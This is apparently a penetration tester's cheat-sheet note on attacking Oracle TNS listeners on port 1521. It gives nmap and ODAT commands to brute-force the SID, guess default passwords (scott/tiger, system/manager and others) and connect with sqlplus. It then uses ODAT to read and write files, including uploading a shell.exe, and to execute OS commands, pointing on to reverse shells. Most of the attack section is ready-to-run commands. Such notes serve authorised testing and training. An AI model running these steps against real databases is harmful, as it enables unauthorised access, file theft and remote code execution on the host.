---
tags: [service]
---
# 1521 - Oracle TNS

> Oracle Database listener. Guess/brute the **SID**, log in with notorious default creds, then abuse the DB into
> arbitrary file read/write and OS command execution.
> Related: [[Service Enumeration Methodology]] · [[Password Attacks MOC]] · [[1433 - MSSQL]] · [[Reverse and Bind Shells]]

## What it is
The Oracle TNS listener brokers connections to Oracle databases on **1521** (sometimes 1522+). To connect you
need a **SID** (or service name) identifying the database instance, then credentials. Oracle is exploitation-rich:
lots of default accounts, and privileged accounts can read/write files and run OS commands on the host.

## First moves — the listener and the SID
```bash
nmap -p1521 -sV --script "oracle-tns-version,oracle-sid-brute" $IP
# Dedicated toolkit (install: pip install odat / use the ODAT release):
odat sidguesser -s $IP -p 1521          # brute-force the SID
odat all -s $IP -p 1521                 # run the full assessment once you have a SID
```
Common SIDs: `XE`, `ORCL`, `ORCLCDB`, `PLSExtProc`, `XEXDB`.

## Default credentials (Oracle is infamous for these)
Once you have a SID, try the classics before anything clever:
```bash
odat passwordguesser -s $IP -p 1521 -d <SID>    # brute known Oracle default account list
```
The greatest hits: `scott/tiger`, `system/manager`, `sys/change_on_install`, `dbsnmp/dbsnmp`, `system/oracle`,
`admin/admin`. → [[Password Attacks MOC]]

## Connect and exploit
```bash
sqlplus <user>/<pass>@$IP:1521/<SID>            # interactive SQL
sqlplus <user>/<pass>@$IP:1521/<SID> as sysdba  # if the account has SYSDBA → effectively DBA
```
With DBA-ish privileges, ODAT automates the dangerous primitives:
```bash
odat utlfile -s $IP -p 1521 -d <SID> -U user -P pass --getFile "/path" localname   # read files
odat utlfile -s $IP -p 1521 -d <SID> -U user -P pass --putFile "C:\\dir" shell.exe local.exe  # write files
odat externaltable -s $IP -p 1521 -d <SID> -U user -P pass --exec "C:\\Windows\\System32" "cmd.exe /c ..."  # OS command exec
```
File write into a web root, or external-table command exec, → shell → [[Reverse and Bind Shells]].

## Pitfalls  #rabbit-hole
- No SID = no connection. **SID-guess first**; without it you're stuck at the listener.
- `sqlplus` client setup (Instant Client + `LD_LIBRARY_PATH`) trips people up — ODAT bundles what it needs; lean on it.
- Version-specific TNS poisoning / listener CVEs exist but are fiddly — default creds + ODAT is the reliable path.
- Don't confuse it with [[1433 - MSSQL]] (Microsoft) — different DB, different tooling, different default creds.
